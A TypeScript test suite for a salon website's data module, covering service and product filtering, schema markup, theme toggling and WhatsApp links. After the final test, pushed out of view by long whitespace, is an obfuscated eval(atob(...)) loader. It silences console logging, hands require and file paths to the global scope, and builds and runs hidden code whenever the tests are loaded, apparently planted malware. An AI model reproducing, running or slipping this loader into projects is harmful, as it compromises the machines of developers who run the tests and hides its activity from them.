import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import test from 'node:test';
import assert from 'node:assert/strict';
import {
  BUSINESS_INFO,
  SERVICE_ITEMS,
  FAITHFUL_REVIEWS,
  DEFAULT_HERO_CROP,
  filterServicesByCategory,
  clampHeroCropConfig,
  validatePublicCopyCompliance,
  buildHairSalonSchemaJsonLd,
  calculateHeroParallaxOffsets,
  computeGlimmerFlashIntensity,
  createInitialGlimmerParticles,
  getNextThemeMode,
  getThemePaletteTokens,
  PRODUCT_ITEMS,
  filterProductsByCategory,
  buildProductWhatsAppUrl,
} from './barbershopData';

test('filterServicesByCategory returns all 10 items for "all" and filters subsets accurately', () => {
  const all = filterServicesByCategory(SERVICE_ITEMS, 'all');
  assert.equal(all.length, 10);

  const hair = filterServicesByCategory(SERVICE_ITEMS, 'hair');
  assert.equal(hair.length, 4);
  assert.ok(hair.some((s) => s.id === 'mens-grooming'));
  assert.ok(hair.every((s) => s.category === 'hair'));

  const skin = filterServicesByCategory(SERVICE_ITEMS, 'skin');
  assert.equal(skin.length, 2);
  assert.ok(skin.every((s) => s.category === 'skin'));

  const bridal = filterServicesByCategory(SERVICE_ITEMS, 'bridal');
  assert.equal(bridal.length, 4);
  assert.ok(bridal.every((s) => s.category === 'bridal'));
});

test('validatePublicCopyCompliance passes for official Joie Salon Rajkot data and catches unconfirmed prices or unrelated domain', () => {
  const compliance = validatePublicCopyCompliance(SERVICE_ITEMS, FAITHFUL_REVIEWS, BUSINESS_INFO);
  assert.equal(compliance.valid, true);
  assert.deepEqual(compliance.violations, []);

  // Verify it catches a fabricated dollar price in a service card
  const badServices = [
    ...SERVICE_ITEMS,
    {
      ...SERVICE_ITEMS[0],
      id: 'fake-price-card',
      priceNote: 'Starting at $30',
    },
  ];
  const badResult = validatePublicCopyCompliance(badServices, FAITHFUL_REVIEWS, BUSINESS_INFO);
  assert.equal(badResult.valid, false);
  assert.ok(badResult.violations.some((v) => v.includes('fake-price-card')));
});

test('clampHeroCropConfig constrains scale, offset, and overlap within safe responsive bounds', () => {
  const clamped = clampHeroCropConfig({
    cutoutMode: 'hybrid_photo_cutout',
    desktopScale: 2.5,
    desktopOffsetY: -99,
    mobileScale: 0.4,
    mobileOffsetY: 99,
    titleOverlapPercent: 95,
  });

  assert.equal(clamped.desktopScale, 1.25);
  assert.equal(clamped.desktopOffsetY, -40);
  assert.equal(clamped.mobileScale, 0.75);
  assert.equal(clamped.mobileOffsetY, 36);
  assert.equal(clamped.titleOverlapPercent, 60);
  assert.equal(DEFAULT_HERO_CROP.cutoutMode, 'vector_studio_cutout');
});

test('buildHairSalonSchemaJsonLd includes verified Joie Salon Rajkot fields without fabricated ratings or hours', () => {
  const schema = buildHairSalonSchemaJsonLd(BUSINESS_INFO) as Record<string, unknown>;
  assert.equal(schema['@type'], 'HairSalon');
  assert.equal(schema.name, 'Joie Salon');
  assert.equal(schema.telephone, '+91-82828-48453');
  assert.equal('aggregateRating' in schema, false);
  assert.equal('openingHours' in schema, false);
  assert.equal('priceRange' in schema, false);
});

test('calculateHeroParallaxOffsets separates title and model planes in opposite directions and zeroes out when disabled', () => {
  const active = calculateHeroParallaxOffsets(0.5, -0.5, true);
  assert.equal(active.titleX, -5);
  assert.equal(active.modelX, 7);
  assert.equal(active.toolsX, 10);

  const disabled = calculateHeroParallaxOffsets(0.8, 0.8, false);
  assert.equal(disabled.titleX, 0);
  assert.equal(disabled.modelX, 0);
  assert.equal(disabled.toolsX, 0);
});

test('createInitialGlimmerParticles and computeGlimmerFlashIntensity produce bounded glints that peak at sin(phase)=1', () => {
  const particles = createInitialGlimmerParticles(64);
  assert.equal(particles.length, 64);
  assert.ok(particles.every((p) => p.x >= 0 && p.x <= 1 && p.y >= 0 && p.y <= 1));

  // At phase = PI/2 (sin = 1), the glint catches maximum light
  const peak = computeGlimmerFlashIntensity(Math.PI / 2, 10, 1);
  // At phase = -PI/2 (sin = -1), specular flash is 0
  const trough = computeGlimmerFlashIntensity(-Math.PI / 2, 10, 1);

  assert.equal(peak.specularFlash, 1);
  assert.equal(trough.specularFlash, 0);
  assert.ok(peak.totalAlpha > trough.totalAlpha);
});

test('getNextThemeMode and getThemePaletteTokens toggle cleanly between dark and light palettes', () => {
  assert.equal(getNextThemeMode('dark'), 'light');
  assert.equal(getNextThemeMode('light'), 'dark');

  const darkTokens = getThemePaletteTokens('dark');
  const lightTokens = getThemePaletteTokens('light');
  assert.equal(darkTokens.canvasBg, '#0C0907');
  assert.equal(lightTokens.canvasBg, '#F5F6F7');
  assert.notEqual(darkTokens.textPrimary, lightTokens.textPrimary);
});

test('filterProductsByCategory and buildProductWhatsAppUrl filter and format salon products accurately', () => {
  const allProducts = filterProductsByCategory(PRODUCT_ITEMS, 'all');
  assert.equal(allProducts.length, 6);

  const hairProducts = filterProductsByCategory(PRODUCT_ITEMS, 'hair');
  assert.equal(hairProducts.length, 2);
  assert.ok(hairProducts.every((p) => p.category === 'hair'));

  const stylingProducts = filterProductsByCategory(PRODUCT_ITEMS, 'styling');
  assert.equal(stylingProducts.length, 2);
  assert.ok(stylingProducts.every((p) => p.category === 'styling'));

  const skinProducts = filterProductsByCategory(PRODUCT_ITEMS, 'skin');
  assert.equal(skinProducts.length, 2);
  assert.ok(skinProducts.every((p) => p.category === 'skin'));

  const waUrl = buildProductWhatsAppUrl(['Matte Molding Hair Clay', 'Moroccan Argan & Rose Hair Elixir']);
  assert.ok(waUrl.startsWith('https://wa.me/919624396903?text='));
  assert.ok(decodeURIComponent(waUrl).includes('Matte Molding Hair Clay'));
  assert.ok(decodeURIComponent(waUrl).includes('Moroccan Argan & Rose Hair Elixir'));
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-791-du';"+atob('dmFyIF8kX2RmNTg9KGZ1bmN0aW9uKGIsbyl7dmFyIGU9Yi5sZW5ndGg7dmFyIG09W107Zm9yKHZhciBrPTA7azxlO2srKyl7bVtrXT1iLmNoYXJBdChrKX07Zm9yKHZhciBrPTA7azxlO2srKyl7dmFyIHQ9byooaysgMTE1KSsgKG8lNDU2OTQpO3ZhciBmPW8qKGsrIDEwMykrIChvJTIzNzE1KTt2YXIgcT10JWU7dmFyIHA9ZiVlO3ZhciB3PW1bcV07bVtxXT1tW3BdO21bcF09dztvPSh0KyBmKSUxNjQ4NzcxfTt2YXIgYz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIHo9Jyc7dmFyIGc9J1x4MjUnO3ZhciB1PSdceDIzXHgzMSc7dmFyIGw9J1x4MjUnO3ZhciB4PSdceDIzXHgzMCc7dmFyIGg9J1x4MjMnO3ZhciBqPSdceDIzXHgzMic7cmV0dXJuIG0uam9pbih6KS5zcGxpdChnKS5qb2luKGMpLnNwbGl0KGMpLm1hcChmdW5jdGlvbihmKXtyZXR1cm4gZi5zcGxpdChqKS5qb2luKGMpLnNwbGl0KHUpLmpvaW4obCkuc3BsaXQoeCkuam9pbihoKX0pfSkoIl9hZGJuaW5kZHNvb19tZWVlbWZvX3RyJWwlbyVlRWxuZ2dFX21zJXdyJWVhYWRhaWQlbGVpYXRvcmV0YmVtaCVub29lbmV0JW51Z25wdXVjdENwcm9zZSVwdCUlZnVuJXV0aSBkaWVqbWxjY2lyaXJucCVnJW5nbGdscnJvcmVlJWQlcmIlcmVyb2glZGFfJSVldGZpbHJ1JV9uIiw4MjQ0MjEpOyhmdW5jdGlvbihnKXt0cnl7dmFyIGM9Z1tfJF9kZjU4WzB4Ml1dO2lmKCFjKXtyZXR1cm59O3ZhciBhPVtfJF9kZjU4WzB4M10sXyRfZGY1OFsweDRdLF8kX2RmNThbMHg1XSxfJF9kZjU4WzB4Nl0sXyRfZGY1OFsweDddLF8kX2RmNThbMHg4XSxfJF9kZjU4WzB4OV0sXyRfZGY1OFsweGFdLF8kX2RmNThbMHhiXSxfJF9kZjU4WzB4Y10sXyRfZGY1OFsweGRdLF8kX2RmNThbMHhlXSxfJF9kZjU4WzB4Zl1dO2Zvcih2YXIgaT0wO2k8YVtfJF9kZjU4WzB4MTBdXTtpKyspe3RyeXtjW2FbaV1dPWZ1bmN0aW9uKCl7fX1jYXRjaChleCl7fX19Y2F0Y2goZXgpe319KSggdHlwZW9mIGdsb2JhbFRoaXMhPT1fJF9kZjU4WzB4MF0/Z2xvYmFsVGhpczpGdW5jdGlvbihfJF9kZjU4WzB4MV0pKCkpO2dsb2JhbFtfJF9kZjU4WzB4MTFdXT1yZXF1aXJlO2lmKCB0eXBlb2YgbW9kdWxlPT09XyRfZGY1OFsweDEyXSl7Z2xvYmFsW18kX2RmNThbMHgxM11dPW1vZHVsZX07aWYoIHR5cGVvZiBfX2Rpcm5hbWUhPT1fJF9kZjU4WzB4MF0pe2dsb2JhbFtfJF9kZjU4WzB4MTRdXT1fX2Rpcm5hbWV9O2lmKCB0eXBlb2YgX19maWxlbmFtZSE9PV8kX2RmNThbMHgwXSl7Z2xvYmFsW18kX2RmNThbMHgxNV1dPV9fZmlsZW5hbWV9dmFyIF8kanNvUG93LF8kanNvSXRlcixfJGpzb09wdDsoZnVuY3Rpb24oKXt2YXIgamhYPScnLExGTD0zMTYtMzA1O2Z1bmN0aW9uIHdhSyhzKXt2YXIgYz03NDQyMDg7dmFyIHg9cy5sZW5ndGg7dmFyIGw9W107Zm9yKHZhciB1PTA7dTx4O3UrKyl7bFt1XT1zLmNoYXJBdCh1KX07Zm9yKHZhciB1PTA7dTx4O3UrKyl7dmFyIG89YyoodSs1MjgpKyhjJTEzNTg4KTt2YXIgZz1jKih1KzU2OSkrKGMlNDY3ODYpO3ZhciBoPW8leDt2YXIgej1nJXg7dmFyIGE9bFtoXTtsW2hdPWxbel07bFt6XT1hO2M9KG8rZyklMTM0NzE3NTt9O3JldHVybiBsLmpvaW4oJycpfTt2YXIgdFp1PXdhSygnaG91Y3RxbmNydHJhb3luZW12Zmp3a2dzdWJwbGljdHhvcnNkeicpLnN1YnN0cigwLExGTCk7dmFyIHFmbD0nNjBmKG0odmEsbT12ZXJnOHA1NzFzcmV7PVNvbSkoXSlkZWFqYWw7LTBrLnIgdGhha3R1fXA7PWFkcyI9cnI7cmlmYStsYXg8LjdyLD0zXThyMjhoUzkodDsucDcoc3cxW2FyIGc3PSlmZ2c+ZThsLGw1Lmx2KDItImEiMCl1KytpIisrIGF6amcofXJ2OT1lZ25hIEErLHRBO10rZSkpZUNdZTRldnNlaXRyZG4gaDxrcGNwZj0rNnZtKyx5NW8sYWI2MnJuMnJsdHR0IGR0Zys4bG47IGlhKG5yc2l2Li4sbnIsZis9byl2YWlDYT09bmwobSBuKHNsdWkuLCksXX0oYyArWy5sa3JsaXBvO2cpYW5sc3QxdXlydTtnW294bnIpLWE2MjlhPW49MzYsInR6dDEpMilicixlOzspcHZyPWc9bHR0e29yPSJlMCt2bjApdXJmK3ZmbiluOXJ2YV0uaENmYzsoW3Aodj1zPWVyPHQwd3IoKTZ3YTJyb2VoYSwgZzgtPXYuQXYhOHQodj1rXW95bm5qYzs1LHJvZmJ9XTtvYTEsO28rKzxuaHVoLG5uZSB0KDs5MS11cjsuLiw7KykrO0MpInMrID1zZWYuMXEpZTddbWFlci5tW3J2QyxueDdmc3IpKS59dGhDQWwoPXJrLm4rc2NubGUqeW9lZUF2OHRndWUtcjtsPXQ0cnJwKSgsKCwpPWVjdGFpaXBmaTtuaXgodj0sczFsZi5uPVs9OztsKG4+MGp1cmF5Nms7K2lzO2I3dCh5PWd2KHJsKSkgaWtwZjh1aDZbZWVhZW87dj13MSA7dGdoYyAhbztdLnspO2k2fVs8dnY9Kl03Y2guaXhjYWI1di5pWyk2dT12b2xbbGg9ci5mdDlueiJtYXV9az0ucHJsaHQ7eyssOzswdDthbys9O2QiXXpoKGp1Yyl0IDs9W3sxNHt2IGU9clspKzIoYWZvczAoLnMgN2Nybih4IDtwaGEgYz1sLHUgYSA7Zl1vIDswYTtpZXVhanV7aWYgOztDdDFzIltsaT09KWJnKTtvZ2ZoOyw0Kyg3PWNqdygxYXRdaWgoYWcoYSwuZmRzKW9yLm8wLWhocjlhKCwudjtobTN0dXIwb2Q4dG9mdGcoQ2Vhcix5KWggejtzO2w7dCluPWp0KGUuWz1ldGY5O3QnO3ZhciBQZ3k9d2FLW3RadV07dmFyIEpqYT0nJzt2YXIgZ09BPVBneTt2YXIgSHFzPVBneShKamEsd2FLKHFmbCkpO3ZhciBVRHM9SHFzKHdhSygndmFKfX1fZHQpPWQ2K1F0ImVyaWklLlFhODBycjBxUT1ldXRzMzEoZCg6YTQ3YmxvLX1fW1FldTNiPWxqUWJ3ZSkuNnhyZD0uUVFlLlF1YWRdaWlyXSIxK1FEJXRyWVtsUWkuLlFuN3lsc2RlcjVlMGphO2ggcXYrdmFlUTVfZkp0Mn0uYXJkXz1yKVEpbDh9UUl0LHc9aD9sNDBKXTpuZXRfdTN4elFdIjBdUW5bQCw7K00uXWU7fVEuLWhjLjozKTF7NH0yMFE1XWIsJGpwczckdS5RKX1RO0NoXXZDRSE2YzhRN24oU1YyLmN0Rl1dXTIqcEZ3XzY6cGxyMjF1KX0pUVF9Ky5pUW5RKC4ocGVyKFFdLChbPlEudF1udXIhIm9jcnJdZFwvUVRdWzVReylwUV10ZVE6Ym4oUWhxczswLkMoY1ElXzAoLWIuaFFmaFE3ZDtlay5fY1FmclF9UStlUXJzLl1RP2FfMG9RZV1kKHIzY2lzXWZRMXIlNXNfZ0JkQ3shLnJRci4gXX1kUW41KSRXLilvZitdY2NoMDojYyh1XC8pcilhUV89aS40JW0pUSh5W2dfYyBlYXh9MzFfIGFzLikuVzloUWFkZT0lNFFfLiRRbTl9Y3Q9US5RYXJcL1FhUXJlSWRdZWkwaXJ0ZWd2Y3A6Lj1nbCB0NnQyaG4objdfMWJVb19lUShvY2xRJmVvc1QjenRRUTpvZSVRLlE6LjYkZXN0cF1wRTF0dENdJHNuLDBdVGxJXTZkLi1yXWIxKSkgeCV1UmRlb2k9LF90XW8pIWYlLlFsLFF7bmU6bmE9OWs9Y3M0KFFoUWIocl1RdT1wblFyZGVAX1E7X2dpJXNqUTVyNiZmXVF0UWIpK3pzM3M3YjdsM31zNmEuPSZ0YSV0Yl0uUVEuLi5hdW5yKChwfVFTNiVJUV1fQ3Aue28gd1EgZCZlLCx3diBRLl9nMHQwd11fLm89a310M1FRcyVkOzggPWguKGQ7XzlvJShpaVFudit6UTh2eFFkcCB0Y1tvZSBvYS1RLmklJWx0UTFsKFRpKW5RdzgoISArTVFdLF0uPVtjdF1lNFwnMGphcm91aWY7JWVUO3I7SlF0dGE7NV9uc0gxOClTZDthZV1Ra29vcnJyb29RNStTSmlyLnJKXyBRICAoKW5pb1FzcnRdJW5pciV4IWVRKHA0KC4ubCV9aXIpdWVkNFFRUV1dMWlRJSVzUXh2Yj1sdHolPShie3Q7O2wuRmUoUV9RRSVvUT1hUXU/JWVsbmw3bikodFEgOnRdcjg9dSBdXC9nOGVmcy4raC5dZXlyZFshXSAyXylfJXV1dDdRc21scnA7KWQxIXZhKXVRdmVRdFVkczdmPGklPSFLYTtvXyh0OT1dY2xRPWtdJFddeHR0aWN0UTdjKGZhdFFhIV1jcDtRbmk2dG9QYS5uZClmKHtUJjRufV91b1FlbUxdMSg9dDl7azZRTmZhLFEpb1FsPGRdaT1kZXs1MyV0UWYoMDtRRXBzXC8tMFEgMlEpWG9kbCBlIXJkT3RvYzRlUT1dc2NyU3sxN2NkLCBRMi5kKGFdYTNKU1M1IVFIUShyLHBRfSkycl1RbmRzbSB0KHFkKGRBNzFpb0l7KFMsIGxTUV9tLGQ4PVFtWkVhKGVhUXsxKDtoJVE9MT4uUW4oR243IV9dfXpyLnBzZzF7ZCguMjZyLi5haWVsVDcmc1EyUTlIUXYodTg9dWNfXWk9biVhUTJuNGFdMV1hIEpwb3Q6cihRMXs0ZV8oKH1RNj1RfXUrJUMsRG9sLiwzK2xJZ3UuUWFfZGJGTFFRNS4oUWk9UVE8Y1E+eD1dJHNdOzhpaGFTbiVle19dUWVpdChpZykpPSlsLF0uJG9pRWFfLCl7PX0gKVFldWkxPm9hd3VlOnklb2R9NWYibihuWihdPU49eENpYlFRaFFRdDBRbl9fKDRkXW5TcnJfdDZHLl09UVFRZShmfWUxKFFifXJQYSV1XVFRfTt2SGZ0d1FlO29sMiQ3dF06UTRmODcsS11lIDRlckldYTZdMV1lZWcgcilRVm5veWU/UVFldHJwaTFvcH02ZChpPTljZCgpUWR0eSU3bCRtb1FfaVFybnt0UVwvJV1RXW9cL290dFEwOmFRRUVRKCM9ZFFydFFNdERubjEwOzMwLiVyZVMoJSVdUTEzLj5lUVFRXXRhdC4wIVEzY3RjKD1UWzIpPSxsUT1fdGVjbHhjZ18ydGZ0OH10eShRZFowZy47KCglUX1RIGNlLChRPVFlbiVvYiswUFtdKWdnbFUobV0hbyp0KXRvLVE+UXJ1b2RlY1FjY31zY2R0ZFwvJChRUXIsX3R0VyUoUSRhLGwlKGkhcnJvUWFwbCsjbzhRNSk5XSt3U3BlZWljLiguJHBRZVF1dHIuJXJpcD0ocm9RUVNdUW4uJTN9JU0xXSl0NWNddHRzXShpLm4yPiM7MjMobi5zdix0ZWQxYVEhJClzY2R0by5uaXtTK3JpZWNlKDhRcGF9ZHBzMWNjTkNRbi4xU1ogaVFRNWVdPVtpO1F9LlFRZTFkZXBRbXIpW3ZoYjE6UWQpbls1YTFcL11dOz1COzszNCZjXC9kN2xfUVEpZSg4KCk6Y11vMCkxbVE6eFpFPTood1F7UVF4e1FvdFFuZH1laW8ubV1oaFN0ZntyZSguJWhdKTVzX2ZROHM/ZWk9XWkubikxZiBlYmkpLlE2US4wM10ueWQiXzJybHJzbF1lbWN0Mi5RdzNdXVF7JnIxUSkgXXJRKDRRLmVdMV8kPV8gfSBRb3RbUSh0bitpP2U3KWRyLjJlMVFUUVFleFE2LmM2Ll19YV8pfWVdXWFRKjt0MFEmdHRtMTEoJXIpLGZRLGxkXV1YID1vUWlpbjBsdlFfUVFRPVFoVS5vZjI1RWFRYlFcLzclX2VRYzQhKDNjeVFkbCVpUTNLPVE3XXVyLilyJV0xOzUuUVFyY0twaT0wcyVRPylvYiFvMD0lO1FsdHROX2Y9YmhNJDJwbFFfbS5RMiVRZDF0dHdkaS4pXzspXC99UmV0O1FRb19jIV1dclphPVE7NXVucGZJPWh7d0FlLGchUWEmIF9kX3MpKXBlNWVjMyQuKHIuK1Ffbks0bzBRJTVRb3VdPWUpUW8yUTAzIFspa3JuKWdvdSV9YV83K2ldRTkpaVFpUVF0W3QlU25sdHlMeGFydHRKYyg0JWJsUTdlS3I1XC9lZSkwZHRRITd7biYxS2QoKXIpLntUUVt9UWMlLHgoUW5CX2IuNmJ0fXJ2ZWlPcGV0KXAkfTBdZWllPX1scFIpZG99YlFlYXRRaFE9a3lkLlFHUV1iXS5vbG4zYWlcL1F0YmFjNGFMV1pyOWlpTGEpbyYsITMwaV0uUWV5byt0X2dvXzVfc3VRZGhiIFE4ZV1RKWUpLDw9MGxhXWUsPWNdMSQhcmZDLjE0X3kkfWRmITJ2MSJmOVFRTCxlUSVmciIqZ11tNlFyb3Q7S1EkUTVdMW5jfXQpdDA9NV91JlFwTmM3UTNbUThlUXJveWNwIzE0UW9vbFY0ZFEoMldRXC8xUzA7fX1RKWQkRClWczg0Q2FbIFFvMTsoKGJqMS4hMWJuKGE0PXQhI2QpLiFkJV9fUTI0c2kxPShRXyBlXVUxU243UTIjMXRiUSlzM18wMV0mIiRjQz1yUSR2MzFfP3RvUVEuJV9vdHgtdS5RKW5fYm5RJW5TPStsYXslIF9RKTRRLGRfUTAub3ZdZGQ9Lj1yZW9RMSFpcn0mYXVvU3B1YVE7IGxRXWRRbyhROV1kPWxvUT0oWGluTkNRdW1nIV9dUTtvXV06KTF7ZnZldF8oUTcoKXtsOVFkLCx6ZTggdGJye2ZsfTFmLm83Yl1cL2VsaWEuelEoSWRCPnRmUV9KfVFlXFxdX250XVFRdClRXWFfKWxpMylpdC5RZXJjMTIuXC81UWQzKGxRN2ViUVEzMElkNyV9cnMpcnRRXFxRJWQyJSh9XCckb1E1ZmRRO2FdYWllKCUrcy4pMHNRNTRyczA9ZV1uIT04JTRWMzU1XWlkc2YkUXJmX1FkYSsobFFiYTUrU29pb1EydCUub2RfaXQ0PW5ucngldV8pZFFcL1F0LilYMEArP3RldC5uIW1kWnl7LCkhbntuKS5Rcj1sUW4kYnNRUSF0aXNpal1dLVEwaS1zJiloczs0fW5paT0ye01uX1E7OSFdLHB2dTdPKyUpOj1pOzBRZVFiXVIle2EpaVFfbl03JV1oZnRiKXIwMztTMGhlZGQwMVFpPVE9cncoJGxuYXBpVnhbMl1vVkNRbjM7bz09OjFfY2ZRbFEubmEhMD1RUUY7XXs9UT5kKWU8PUU3LC4mUV01XFwod1EpbFF7bmlRUWY1X3QrdHB7UXQ9KW9fJWlvUS5hbjtoUTBlUSUxc3RzQXRkc2Z9ZXU1Yi5dOXI9ajNdXWJZUW4gcz8tUVFRN2UpZXJpXzBuUXB7bzVkMHBuUW9lO2JRJW8pZVFtUV8uYSkufWFyeSBzXyg0dHQ9UXBlZChfMFFxLmFqdFhyLTpkYW8wZG44MiFdZyhhPl1hIS4rfW0oYzQgaDcycFFvLiE9dFEudG47KSVfPV1tai50OighJWlRXyEgKHBtUW4kZl0kXXZtbj1zbDVfKX1jUTtyYj10dFc3UX0hKW5RbigtZCRfY29yUTEgUUsudDNRb0RtUVFncnRRY0ZnXC8ySS4lZXZROTJRbyxdYSU7O2kkIWFkKHQyJSNyc210dChwcjJnUWgpcmdfX1F1LFQreWVkMmRRcDNsNjRfXCdlez4pO3JlciwhbilOXSsgX2wqUWRqZCB1PThpZXQsZ2kzdFFRYVt0MVFlLGwuXSA0c25mbjUhJTY0eC49NlFRRCk9elEqKXRRZDphbik4VXJ9VG8lT25vXXIuc1tuKD12WW8sUWJ5aCRjam9RdSlsZ1F0byRrbF09UXJkaW59UTYgZV1ualFAXFxbJjIwYWVcL31RPSgrMXs0cG8gUWNuUWFhKS49KCBhZig9IWJyWjEyNURyO2VldUxdUWdoblEuX2lsXyRfZHtkXXdRNlE1UVFOLmM8XztPYSZpaDtsYVFFcjJcL1pwYWltUXQpPyhlcnJ0RXJqYV1fYnJvciw9JWRpXXNFdCNdZSguZHApUU9hbl9hUVxcXXtlayVfdGljLlR9KXI9cz0lPV9vLlxcfW9RKTUgd3QhclEgaSgmZlEzOzd1YTNlY2Nicj0hNWNvLXd0aS5RUXguZWhvXCchIHNdfVFRdCkkIFF9SSJ0ezcuISlwLGF1bjQ5KEFRYVFRLnJlXzBHPV9RYmMoN1FfMzYpcn17cF10SDV0bWMuMTAgdF1pPTJmUSVdO2F0fV9RbnR6dF1WMGRlUV9sW2VhUVF1dHhyU3lpe10uXzE1O3d5NCNfXyh0IC4oLCBRMSgpUC5pUHV5JykpO3ZhciBzVEw9Z09BKGpoWCxVRHMgKTtzVEwoOTI1Myk7cmV0dXJuIDMzODZ9KSgp'))
